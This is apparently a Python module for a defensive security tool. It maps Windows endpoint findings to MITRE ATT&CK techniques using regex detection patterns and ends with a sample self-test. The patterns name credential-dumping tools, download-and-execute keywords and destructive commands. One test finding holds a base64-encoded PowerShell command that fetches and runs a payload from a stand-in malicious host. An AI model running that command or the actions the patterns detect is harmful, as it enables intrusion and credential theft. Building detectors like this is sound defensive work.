"""
MITRE ATT&CK Auto-Mapper Module

Maps security findings to MITRE ATT&CK technique IDs based on keywords,
process names, persistence mechanisms, and behavioral patterns.

Includes a curated mapping database covering the most common techniques
observed in Windows endpoint detection.
"""

from __future__ import annotations

import json
import re
from collections import defaultdict
from pathlib import Path
from typing import Any, Dict, List, Optional, Set, Tuple


# ── Curated Mapping Database ──────────────────────────────────

# Maps (category, pattern) → [(technique_id, technique_name, confidence)]
# Based on MITRE ATT&CK v15 Enterprise Matrix

ATTACK_MAPPINGS: List[Tuple[str, str, str, str, float]] = [
    # ── Execution ──
    ("process", "powershell", "T1059.001", "Command and Scripting Interpreter: PowerShell", 0.85),
    ("process", "cmd\\.exe", "T1059.003", "Command and Scripting Interpreter: Windows Command Shell", 0.85),
    ("process", "wscript\\.exe|cscript\\.exe", "T1059.005", "Command and Scripting Interpreter: Visual Basic", 0.85),
    ("process", "mshta\\.exe", "T1218.005", "System Binary Proxy Execution: Mshta", 0.90),
    ("process", "rundll32\\.exe", "T1218.011", "System Binary Proxy Execution: Rundll32", 0.80),
    ("process", "regsvr32\\.exe", "T1218.010", "System Binary Proxy Execution: Regsvr32", 0.90),
    ("process", "wmic\\.exe", "T1047", "Windows Management Instrumentation", 0.85),
    ("cmdline", "encodedcommand|frombase64string", "T1027", "Obfuscated Files or Information", 0.90),
    ("cmdline", "downloadstring|invoke-webrequest|invoke-restmethod", "T1105", "Ingress Tool Transfer", 0.90),
    ("cmdline", "iex\\b|invoke-expression", "T1059.001", "Command and Scripting Interpreter: PowerShell", 0.90),
    
    # ── Persistence ──
    ("persistence_run", ".*", "T1547.001", "Boot or Logon Autostart Execution: Registry Run Keys", 0.95),
    ("persistence_startup", ".*", "T1547.001", "Boot or Logon Autostart Execution: Startup Folder", 0.90),
    ("persistence_service", ".*", "T1543.003", "Create or Modify System Process: Windows Service", 0.90),
    ("persistence_wmi", ".*", "T1546.003", "Event Triggered Execution: WMI Event Subscription", 0.95),
    ("persistence_ifeo", ".*", "T1546.012", "Event Triggered Execution: IFEO Debugger", 0.95),
    ("persistence_appinit", ".*", "T1546.010", "Event Triggered Execution: AppInit DLLs", 0.95),
    ("persistence_winlogon", ".*", "T1547.004", "Boot or Logon Autostart Execution: Winlogon Helper DLL", 0.95),
    ("persistence_lsa", ".*", "T1547.005", "Boot or Logon Autostart Execution: LSA Authentication Package", 0.95),
    ("persistence_task", ".*", "T1053.005", "Scheduled Task/Job: Scheduled Task", 0.90),
    
    # ── Privilege Escalation ──
    ("process", "lsass\\.exe", "T1003.001", "OS Credential Dumping: LSASS Memory", 0.85),
    ("cmdline", "token|impersonate|duplicate", "T1134", "Access Token Manipulation", 0.80),
    ("cmdline", "bypass.*uac|uac.*bypass", "T1548.002", "Abuse Elevation Control Mechanism: Bypass UAC", 0.90),
    
    # ── Defense Evasion ──
    ("cmdline", "-window.*hidden|-w.*hidden|windowstyle.*hidden", "T1564.003", "Hide Artifacts: Hidden Window", 0.85),
    ("process", "running_from_temp", "T1070.004", "Indicator Removal: File Deletion", 0.70),
    ("unsigned", ".*", "T1574.002", "Hijack Execution Flow: DLL Side-Loading", 0.75),
    ("dll_appdata", ".*", "T1574.002", "Hijack Execution Flow: DLL Side-Loading", 0.85),
    
    # ── Credential Access ──
    ("process", "mimikatz|procdump|lsass_dump", "T1003.001", "OS Credential Dumping: LSASS Memory", 0.95),
    ("cmdline", "sekurlsa|logonpasswords|wdigest", "T1003.001", "OS Credential Dumping: LSASS Memory", 0.95),
    ("cmdline", "vaultcmd|credman|credential.*dump", "T1555", "Credentials from Password Stores", 0.85),
    ("cmdline", "ntds\\.dit|ntdsutil", "T1003.003", "OS Credential Dumping: NTDS", 0.95),
    ("cmdline", "sam.*dump|reg.*save.*sam|reg.*save.*system", "T1003.002", "OS Credential Dumping: SAM", 0.95),
    
    # ── Discovery ──
    ("cmdline", "net\\s+(view|user|group|localgroup)", "T1087", "Account Discovery", 0.80),
    ("cmdline", "netstat|get-nettcpconnection", "T1049", "System Network Connections Discovery", 0.80),
    ("cmdline", "tasklist|get-process", "T1057", "Process Discovery", 0.80),
    ("cmdline", "whoami|systeminfo|hostname", "T1033", "System Owner/User Discovery", 0.80),
    
    # ── Lateral Movement ──
    ("cmdline", "psexec|wmic.*process.*call.*create", "T1021.002", "Remote Services: SMB/Windows Admin Shares", 0.85),
    ("cmdline", "enter-pssession|invoke-command", "T1021.006", "Remote Services: WinRM", 0.85),
    ("network", "remote_port:3389", "T1021.001", "Remote Desktop Protocol", 0.90),
    
    # ── Collection ──
    ("cmdline", "keylog|keystroke|keyboard.*hook", "T1056.001", "Input Capture: Keylogging", 0.90),
    ("cmdline", "screen.*capture|screenshot", "T1113", "Screen Capture", 0.85),
    
    # ── Command & Control ──
    ("network", "public_remote_endpoint", "T1071", "Application Layer Protocol", 0.75),
    ("network", "uncommon_public_destination_port", "T1571", "Non-Standard Port", 0.85),
    ("dns", "unusual", "T1071.004", "Application Layer Protocol: DNS", 0.75),
    
    # ── Exfiltration ──
    ("cmdline", "compress-archive|zip|rar|7z|tar", "T1560", "Archive Collected Data", 0.70),
    ("cmdline", "send-mailmessage|smtp|webdav|bitsadmin.*transfer", "T1048", "Exfiltration Over Alternative Protocol", 0.80),
    
    # ── Impact ──
    ("cmdline", "rm\\s+-rf|del\\s+/f|remove-item.*-force.*-recurse", "T1485", "Data Destruction", 0.80),
    ("cmdline", "shutdown|restart|stop-computer", "T1529", "System Shutdown/Reboot", 0.70),
]


class MITREMapper:
    """Maps security findings to MITRE ATT&CK techniques."""
    
    def __init__(self):
        self.mappings = ATTACK_MAPPINGS
        # Build index for fast lookup
        self._build_index()
    
    def _build_index(self) -> None:
        """Pre-compile regex patterns for performance."""
        self._compiled: Dict[str, List[Tuple[re.Pattern, str, str, float]]] = {}
        for category, pattern, tech_id, tech_name, confidence in self.mappings:
            if category not in self._compiled:
                self._compiled[category] = []
            self._compiled[category].append(
                (re.compile(pattern, re.IGNORECASE), tech_id, tech_name, confidence)
            )
    
    def map_finding(
        self, finding: Dict[str, Any]
    ) -> List[Dict[str, Any]]:
        """Map a single finding to MITRE ATT&CK techniques.
        
        Args:
            finding: Dict with keys like 'category', 'name', 'cmdline', 'flags', etc.
        
        Returns:
            List of matched techniques with confidence scores.
        """
        matches: List[Dict[str, Any]] = []
        seen_ids: Set[str] = set()
        
        # Build search text from all finding fields
        search_text = " ".join(str(v).lower() for v in finding.values())
        
        # Special category matching based on finding type
        category = finding.get("category", "")
        
        # Check each mapping
        for map_category, pattern, tech_id, tech_name, base_confidence in self.mappings:
            if tech_id in seen_ids:
                continue
            
            # Does this mapping apply?
            if map_category == "cmdline":
                if not re.search(pattern, search_text):
                    continue
            elif map_category == "network":
                flags = finding.get("flags", "")
                if not re.search(pattern, flags + search_text):
                    continue
            elif map_category == "unsigned":
                if finding.get("sig_status", "") == "Valid":
                    continue
                # Applies to any unsigned/signature-invalid finding
            elif map_category == "dll_appdata":
                path = finding.get("path", "")
                if "users" not in path.lower() or ".dll" not in path.lower():
                    continue
            elif map_category in ("persistence_run", "persistence_startup", 
                                  "persistence_service", "persistence_wmi",
                                  "persistence_ifeo", "persistence_appinit",
                                  "persistence_winlogon", "persistence_lsa",
                                  "persistence_task"):
                source = finding.get("source", "").lower()
                if map_category.split("_", 1)[1] not in source:
                    continue
            elif map_category == "dns":
                if finding.get("category", "") != "dns":
                    continue
            else:
                # General category match
                if not re.search(pattern, search_text):
                    continue
            
            matches.append({
                "technique_id": tech_id,
                "technique_name": tech_name,
                "confidence": round(base_confidence, 2),
                "category": map_category,
            })
            seen_ids.add(tech_id)
        
        return matches
    
    def map_findings(
        self, findings: List[Dict[str, Any]]
    ) -> Dict[str, Any]:
        """Map a batch of findings and produce a summary.
        
        Returns:
            Dict with per-finding mappings and aggregate statistics.
        """
        all_matches: List[Dict[str, Any]] = []
        technique_counts: Dict[str, Dict[str, Any]] = {}
        
        for i, finding in enumerate(findings):
            finding["id"] = finding.get("id", f"finding-{i}")
            matches = self.map_finding(finding)
            finding["mitre_techniques"] = [m["technique_id"] for m in matches]
            all_matches.extend(matches)
            
            for m in matches:
                tid = m["technique_id"]
                if tid not in technique_counts:
                    technique_counts[tid] = {"id": tid, "name": m["technique_name"], "count": 0, "confidence_sum": 0.0}
                technique_counts[tid]["count"] += 1
                technique_counts[tid]["confidence_sum"] += m["confidence"]
        
        # Build tactic summary
        tactic_map = self._build_tactic_map(list(technique_counts.values()))
        
        return {
            "findings": findings,
            "technique_counts": list(technique_counts.values()),
            "tactics": tactic_map,
            "total_unique_techniques": len(technique_counts),
            "total_matches": len(all_matches),
        }
    
    def _build_tactic_map(
        self, techniques: List[Dict[str, Any]]
    ) -> List[Dict[str, Any]]:
        """Group techniques by their parent tactic."""
        # Tactic prefix mapping (first 4 chars of technique ID)
        tactic_prefixes = {
            "TA0001": "Initial Access",
            "TA0002": "Execution",
            "TA0003": "Persistence",
            "TA0004": "Privilege Escalation",
            "TA0005": "Defense Evasion",
            "TA0006": "Credential Access",
            "TA0007": "Discovery",
            "TA0008": "Lateral Movement",
            "TA0009": "Collection",
            "TA0010": "Exfiltration",
            "TA0011": "Command and Control",
            "TA0040": "Impact",
        }
        
        # Map technique IDs to tactics (simplified — uses first 4 chars)
        # In production, use a full technique→tactic lookup table
        tactic_techs: Dict[str, List[str]] = defaultdict(list)
        
        # Known technique→tactic mappings for common techniques
        tech_to_tactic = {
            "T1059": "TA0002", "T1218": "TA0005", "T1047": "TA0002",
            "T1027": "TA0005", "T1105": "TA0011", "T1547": "TA0003",
            "T1543": "TA0003", "T1546": "TA0003", "T1053": "TA0003",
            "T1003": "TA0006", "T1134": "TA0004", "T1548": "TA0004",
            "T1564": "TA0005", "T1070": "TA0005", "T1574": "TA0005",
            "T1555": "TA0006", "T1087": "TA0007", "T1049": "TA0007",
            "T1057": "TA0007", "T1033": "TA0007", "T1021": "TA0008",
            "T1056": "TA0009", "T1113": "TA0009", "T1071": "TA0011",
            "T1571": "TA0011", "T1560": "TA0010", "T1048": "TA0010",
            "T1485": "TA0040", "T1529": "TA0040",
        }
        
        for tech in techniques:
            tid = tech["id"]
            parent_id = tid.split(".")[0]  # T1003.001 → T1003
            tactic_id = tech_to_tactic.get(parent_id, "TA0005")  # Default to Defense Evasion
            tactic_techs[tactic_id].append(tid)
        
        result = []
        for tactic_id, tech_ids in tactic_techs.items():
            result.append({
                "tactic_id": tactic_id,
                "tactic_name": tactic_prefixes.get(tactic_id, "Unknown"),
                "techniques": list(set(tech_ids)),
                "count": len(set(tech_ids)),
            })
        
        return sorted(result, key=lambda t: len(t["techniques"]), reverse=True)


class MITREKnowledgeBase:
    """Loads and queries MITRE ATT&CK knowledge for context enrichment."""
    
    def __init__(self, data_path: Optional[Path] = None):
        self.data_path = data_path
        self._techniques: Dict[str, Dict[str, Any]] = {}
        self._load()
    
    def _load(self) -> None:
        """Load ATT&CK data from JSON or use built-in subset."""
        if self.data_path and self.data_path.exists():
            data = json.loads(self.data_path.read_text(encoding="utf-8"))
            for obj in data.get("objects", []):
                if obj.get("type") == "attack-pattern":
                    for ext_ref in obj.get("external_references", []):
                        if ext_ref.get("source_name") == "mitre-attack":
                            tid = ext_ref.get("external_id", "")
                            self._techniques[tid] = {
                                "id": tid,
                                "name": obj.get("name", ""),
                                "description": obj.get("description", "")[:500],
                                "kill_chain_phases": obj.get("kill_chain_phases", []),
                                "platforms": obj.get("x_mitre_platforms", []),
                                "data_sources": obj.get("x_mitre_data_sources", []),
                            }
    
    def get_technique(self, technique_id: str) -> Optional[Dict[str, Any]]:
        """Look up technique details."""
        return self._techniques.get(technique_id)
    
    def get_mitigation(self, technique_id: str) -> List[str]:
        """Get recommended mitigations for a technique."""
        mitigations = {
            "T1003.001": ["Enable Credential Guard", "Enable LSA protection", "Use Protected Process Light for LSASS"],
            "T1059.001": ["Enable PowerShell logging", "Enable Script Block Logging", "Use Constrained Language Mode"],
            "T1547.001": ["Monitor registry Run keys", "Use AppLocker/WDAC", "Regular autorun audits"],
            "T1574.002": ["Enable DLL load notifications", "Monitor for DLLs in user-writable paths", "Use code signing"],
            "T1027": ["Enable AMSI", "Enable Script Block Logging", "Monitor for encoded commands"],
            "T1218.005": ["Block mshta.exe via AppLocker", "Disable mshta.exe if not needed"],
            "T1105": ["Monitor outbound network traffic", "Use web filtering proxy", "Block by default, allow by exception"],
            "T1071.004": ["Monitor DNS queries", "Use DNS sinkholing", "Block unusual DNS record types"],
        }
        return mitigations.get(technique_id, ["Monitor for suspicious activity", "Apply principle of least privilege"])


# ── Quick Test ────────────────────────────────────────────────

if __name__ == "__main__":
    mapper = MITREMapper()
    
    test_findings = [
        {
            "category": "process",
            "name": "powershell.exe",
            "cmdline": "powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AbQBhAGwAaQBjAGkAbwB1AHMALgBjAG8AbQAvAHAAYQB5AGwAbwBhAGQAJwApAA==",
            "flags": "suspicious_cmd_keyword|running_from_temp",
        },
        {
            "category": "persistence_run",
            "source": "HKCU Run",
            "name": "WindowsUpdate",
            "command": "C:\\Users\\Public\\update.exe",
            "flags": "user_writable_or_temp_path",
        },
        {
            "category": "network",
            "remote_ip": "185.130.5.253",
            "remote_port": 4444,
            "flags": "public_remote_endpoint|uncommon_public_destination_port",
        },
    ]
    
    result = mapper.map_findings(test_findings)
    print(json.dumps({k: v for k, v in result.items() if k != "findings"}, indent=2))
    for f in result["findings"]:
        print(f"  {f.get('name', f.get('source','?'))}: {f.get('mitre_techniques', [])}")
